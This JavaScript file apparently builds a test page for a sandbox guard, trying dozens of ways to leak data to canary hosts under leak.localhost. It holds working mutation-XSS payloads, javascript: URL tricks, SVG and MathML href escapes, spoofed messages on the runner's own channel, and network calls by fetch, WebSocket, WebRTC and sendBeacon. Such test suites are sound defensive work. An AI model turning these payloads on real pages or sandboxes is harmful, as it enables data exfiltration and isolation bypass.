// A document that tries every way past the guard (decision 0036's brief names them). Each host name carries the place and attack number, so a
// looked-up name says which attack got out. Opened outside Herculaneum, the same document must reach the listeners.
export const advDoc = (place, ports) => `<!doctype html><html><head><title>Adversarial set</title>
<style>body{font:13px system-ui;margin:12px}#out{white-space:pre-wrap;font:11px ui-monospace}</style></head><body>
<h1>Adversarial set</h1><p id="secret">Renewal price agreed with the supplier: 41 200 euros.</p>
<p><a id="stat" href="#top">a static link</a></p>
<template id="tpl"><iframe srcdoc="<p>from a template</p>"></iframe><meta http-equiv="refresh" content="0;url=http://tpl-meta.${place}.leak.localhost:${ports.tcp}/"><p class="tp">template text</p></template>
<div id="zone"></div><pre id="out">waiting</pre>
<script>
var H = '.${place}.leak.localhost', P = ${ports.tcp}, U = ${ports.udp};
var url = function (n) { return 'http://adv' + n + H + ':' + P + '/' + n; };
var log = [], zone = document.getElementById('zone');
function t(name, f) { try { var r = f(); log.push(name + ': ' + (r === undefined ? 'done' : r)); } catch (e) { log.push(name + ': threw ' + (e && e.name)); } }
function el(tag, attrs, parent) { var e = document.createElement(tag); for (var k in attrs) e.setAttribute(k, attrs[k]); (parent || zone).appendChild(e); return e; }
function ns(n, tag, attrs, parent) { var e = document.createElementNS(n, tag); for (var k in attrs) e.setAttribute(k, attrs[k]); (parent || zone).appendChild(e); return e; }
var SVG = 'http://www.w3.org/2000/svg', MATH = 'http://www.w3.org/1998/Math/MathML', XL = 'http://www.w3.org/1999/xlink';
// 1 script-made link, meta, base, iframe, srcdoc, object, embed, form
t('link dns-prefetch', function () { el('link', { rel: 'dns-prefetch', href: '//adv1' + H }, document.head); });
t('link preconnect', function () { el('link', { rel: 'preconnect', href: url(2) }, document.head); });
t('link prefetch', function () { el('link', { rel: 'prefetch', href: url(3) }, document.head); });
t('link stylesheet', function () { el('link', { rel: 'stylesheet', href: url(4) }, document.head); });
t('link modulepreload', function () { el('link', { rel: 'modulepreload', href: url(5) }, document.head); });
t('meta refresh', function () { el('meta', { 'http-equiv': 'refresh', content: '0;url=' + url(6) }, document.head); });
t('base', function () { el('base', { href: url(7) }, document.head); });
t('iframe src', function () { el('iframe', { src: url(8) }); });
t('iframe srcdoc', function () { el('iframe', { srcdoc: '<img src=' + url(9) + '><script>new Image().src="' + url(10) + '"<\\/script>' }); });
t('object', function () { el('object', { data: url(11) }); });
t('embed', function () { el('embed', { src: url(12) }); });
t('form', function () { var f = el('form', { action: url(13), method: 'post' }); el('input', { name: 'q', value: 'x' }, f); window.__form = f; });
// 2 rel changes
t('a rel prefetch', function () { el('a', { href: '#x', rel: 'prefetch' }); });
t('static a rel', function () { var a = document.getElementById('stat'); a.setAttribute('rel', 'preconnect'); a.relList && a.relList.add && a.relList.add('dns-prefetch'); });
t('a outside href', function () { el('a', { href: 'http://adv14a' + H + ':' + P + '/' }).textContent = 'outside'; });
t('static a outside href', function () { document.getElementById('stat').href = 'http://adv14b' + H + ':' + P + '/'; });
// 3 javascript: addresses
t('a javascript:', function () { el('a', { href: 'javascript:new Image().src="' + url(15) + '"' }).textContent = 'js'; });
t('a java\\tscript:', function () { el('a', { href: 'java\\tscript:alert(1)' }); });
t('location javascript:', function () { location.href = 'javascript:new Image().src="' + url(16) + '"'; return location.href.slice(0, 40); });
// 4 handler attributes
t('img onerror', function () { el('img', { src: 'x', onerror: 'new Image().src="' + url(17) + '"' }); });
t('div onclick', function () { var d = el('div', { onclick: 'new Image().src="' + url(18) + '"' }); d.textContent = 'click me'; d.id = 'clickme'; });
t('body onload attr', function () { document.body.setAttribute('onload', 'new Image().src="' + url(19) + '"'); });
// 5 SVG and MathML
t('svg a', function () { var s = ns(SVG, 'svg', { width: '10', height: '10' }); var a = ns(SVG, 'a', { href: url(20) }, s); a.setAttributeNS(XL, 'xlink:href', url(21)); ns(SVG, 'rect', { width: '10', height: '10' }, a); });
t('svg script', function () { var s = ns(SVG, 'svg', {}); var sc = ns(SVG, 'script', {}, s); sc.textContent = 'new Image().src="' + url(22) + '"'; });
t('svg foreignObject', function () { var s = ns(SVG, 'svg', {}); var fo = ns(SVG, 'foreignObject', {}, s); el('iframe', { src: url(23) }, fo); });
t('svg animate href', function () { var s = ns(SVG, 'svg', {}); var a = ns(SVG, 'a', {}, s); ns(SVG, 'animate', { attributeName: 'href', to: 'javascript:alert(1)', begin: '0s' }, a); ns(SVG, 'set', { attributeName: 'href', to: url(24) }, a); });
t('svg use outside', function () { var s = ns(SVG, 'svg', {}); ns(SVG, 'use', { href: url(25) + '#a' }, s); });
t('svg image', function () { var s = ns(SVG, 'svg', {}); ns(SVG, 'image', { href: url(26) }, s); });
t('svg fill url()', function () { var s = ns(SVG, 'svg', {}); ns(SVG, 'rect', { width: '5', height: '5', fill: 'url(' + url(27) + '#g)', onload: 'alert(1)' }, s); });
t('svg feImage', function () { var s = ns(SVG, 'svg', {}); var f = ns(SVG, 'filter', { id: 'f' }, s); ns(SVG, 'feImage', { href: url(28) }, f); });
t('mathml href', function () { var m = ns(MATH, 'math', {}); ns(MATH, 'mi', { href: url(29) }, m).textContent = 'x'; });
t('mathml annotation-xml', function () { var m = ns(MATH, 'math', {}); var s = ns(MATH, 'semantics', {}, m); var a = ns(MATH, 'annotation-xml', { encoding: 'text/html' }, s); el('iframe', { src: url(30) }, a); });
t('mathml maction', function () { var m = ns(MATH, 'math', {}); ns(MATH, 'maction', { actiontype: 'statusline' }, m); });
// 6 markup strings
var markup = function (n) { return '<link rel="dns-prefetch" href="//adv' + n + 'a' + H + '"><iframe src="' + url(n) + '"></iframe><img src="x" onerror="new Image().src=\\'' + url(n) + '\\'"><a href="javascript:void 0">j</a><svg><a href="' + url(n) + '"><text>t</text></a></svg><math><mtext><link rel="preconnect" href="' + url(n) + '"></mtext></math><form action="' + url(n) + '"></form><p class="ok-' + n + '">kept text ' + n + '</p>'; };
t('innerHTML', function () { el('div', { id: 'ih' }).innerHTML = markup(31); });
t('insertAdjacentHTML', function () { el('div', { id: 'iah' }).insertAdjacentHTML('beforeend', markup(32)); });
t('outerHTML', function () { var d = el('div', { id: 'oh' }); d.outerHTML = markup(33); });
t('document.write', function () { document.write(markup(34)); });
t('DOMParser', function () { var d = new DOMParser().parseFromString(markup(35), 'text/html'); var w = el('div', { id: 'dp' }); while (d.body.firstChild) w.appendChild(document.importNode ? document.importNode(d.body.firstChild, true) : d.body.firstChild); });
t('template clone', function () { var tp = document.createElement('template'); tp.innerHTML = markup(36); el('div', { id: 'tc' }).appendChild(tp.content.cloneNode(true)); });
t('static template moved', function () { var tp = document.getElementById('tpl'); var c = tp.content; el('div', { id: 'stm' }).appendChild(c); });
t('mXSS noscript', function () { el('div', { id: 'mx' }).innerHTML = '<noscript><p title="</noscript><img src=x onerror=alert(1)>">'; });
t('mXSS svg style', function () { el('div', { id: 'mx2' }).innerHTML = '<svg><style><img src=x onerror="new Image().src=\\'' + url(37) + '\\'"></style></svg>'; });
// 7 other URL attributes and clobbering
t('img srcset', function () { el('img', { srcset: url(38) + ' 1x', alt: 'srcset' }); });
t('img outside src', function () { el('img', { src: url(39), alt: 'src' }); });
t('video poster', function () { el('video', { poster: url(40), src: url(41) }); });
t('button formaction', function () { el('button', { formaction: url(42) }).textContent = 'fa'; });
t('a ping', function () { el('a', { href: '#p', ping: url(43) }); });
t('style @import', function () { el('style', {}, document.head).textContent = '@import url(' + url(44) + '); #zone{background:url(' + url(45) + ')} @font-face{font-family:X;src:url(' + url(46) + ')} p{font-family:X}'; });
t('style attribute url()', function () { el('div', { style: 'background-image:url(' + url(47) + ');width:4px;height:4px' }); });
t('img name clobber', function () { el('img', { name: 'querySelector', src: 'data:,' }); });
t('nonce and is', function () { el('div', { nonce: 'abc', is: 'x-y' }); });
t('custom element shadow', function () { var x = el('x-frame', {}); var r = x.attachShadow({ mode: 'closed' }); var f = document.createElement('iframe'); f.src = url(48); r.appendChild(f); var l = document.createElement('link'); l.rel = 'dns-prefetch'; l.href = '//adv48b' + H; r.appendChild(l); });
// 8 navigation, last, so the control page opened outside has sent everything else first
setTimeout(function () {
  t('window.open', function () { return String(window.open(url(49))); });
  t('history.pushState outside', function () { history.pushState({}, '', url(50)); return location.href.slice(0, 40); });
  t('form submit', function () { if (window.__form && window.__form.submit) window.__form.submit(); });
  t('location.assign outside', function () { location.assign(url(51)); });
  show();
}, 3500);
// 9 the runner's own channel, spoofed
t('spoofed patch', function () {
  var ops = [['create', 1, 0, 'iframe'], ['create', 777777777, 0, 'iframe'], ['attr', 777777777, 'src', url(52)], ['children', 2, [777777777]], ['create', 777777778, 0, 'script'], ['children', 3, [777777778]], ['attr', 1, 'onload', 'alert(1)']];
  if (typeof __hostPost === 'function') { __hostPost(JSON.stringify({ t: 'patch', ops: ops })); return 'engine channel'; }
  if (typeof importScripts === 'function') { postMessage({ t: 'patch', ops: ops }); return 'worker channel'; }
  return 'no channel (outside)';
});
t('spoofed call', function () { var m = { t: 'call', id: 0, method: 'open', args: [url(53)] }; if (typeof __hostPost === 'function') __hostPost(JSON.stringify(m)); else if (typeof importScripts === 'function') postMessage(m); });
// 10 the runtime's realm: network and code from here
function T(name, f) { try { var r = f(); if (r && r.then) r.then(function (v) { log.push(name + ': ' + v); show(); }, function (e) { log.push(name + ': refused ' + (e && e.name)); show(); }); else log.push(name + ': ' + r); } catch (e) { log.push(name + ': threw ' + (e && e.name)); } }
T('fetch', function () { return typeof fetch === 'function' ? fetch(url(60)).then(function () { return 'reached'; }) : 'absent'; });
T('XMLHttpRequest', function () { if (typeof XMLHttpRequest !== 'function') return 'absent'; var x = new XMLHttpRequest(); x.open('GET', url(61)); x.send(); return 'sent'; });
T('WebSocket', function () { return typeof WebSocket === 'function' ? (new WebSocket('ws://adv62' + H + ':' + P + '/'), 'made') : 'absent'; });
T('EventSource', function () { return typeof EventSource === 'function' ? (new EventSource(url(63)), 'made') : 'absent'; });
T('WebTransport', function () { return typeof WebTransport === 'function' ? new WebTransport('https://adv64' + H + ':' + U + '/').ready.then(function () { return 'ready'; }) : 'absent'; });
T('importScripts', function () { return typeof importScripts === 'function' ? (importScripts(url(65)), 'ran') : 'absent'; });
T('Worker outside', function () { return typeof Worker === 'function' ? (new Worker(url(66)), 'made') : 'absent'; });
T('nested blob worker fetch', function () { if (typeof Worker !== 'function' || typeof Blob !== 'function') return 'absent'; var w = new Worker(URL.createObjectURL(new Blob(['fetch("' + url(67) + '").then(function(){postMessage("reached")},function(e){postMessage("refused "+e.name)});postMessage("rtc "+typeof RTCPeerConnection)']))); return new Promise(function (r) { var got = []; w.onmessage = function (e) { got.push(e.data); if (got.length > 1) r(got.join(', ')); }; w.onerror = function () { r('worker refused'); }; setTimeout(function () { r(got.join(', ') || 'no answer'); }, 2500); }); });
T('FontFace', function () { return typeof FontFace === 'function' ? new FontFace('Y', 'url(' + url(68) + ')').load().then(function () { return 'loaded'; }) : 'absent'; });
T('sendBeacon', function () { return typeof navigator !== 'undefined' && navigator.sendBeacon ? String(navigator.sendBeacon(url(69), 'x')) : 'absent'; });
T('RTCPeerConnection', function () { if (typeof RTCPeerConnection !== 'function') return 'absent'; var pc = new RTCPeerConnection({ iceServers: [{ urls: 'stun:adv70' + H + ':' + U }, { urls: 'stun:127.0.0.1:' + U }] }); pc.createDataChannel('x'); return pc.createOffer().then(function (o) { return pc.setLocalDescription(o); }).then(function () { return 'gathering'; }); });
T('eval', function () { return eval('1 + 1') === 2 ? 'ran' : 'no'; });
T('new Function', function () { return new Function('return 2')() === 2 ? 'ran' : 'no'; });
T('Image()', function () { if (typeof Image !== 'function') return 'absent'; var i = new Image(); i.src = url(71); return 'made'; });
T('indexedDB', function () { return typeof indexedDB === 'undefined' ? 'absent' : (indexedDB.open('x'), 'opened'); });
T('localStorage', function () { return localStorage.length + ' keys'; });
T('document.cookie', function () { return document.cookie.length + ' chars'; });
T('parent', function () { return parent === window ? 'same window' : 'a parent'; });
function show() { document.getElementById('out').textContent = log.join('\\n'); }
show(); setTimeout(show, 1500); setTimeout(show, 3000);
</script></body></html>`;
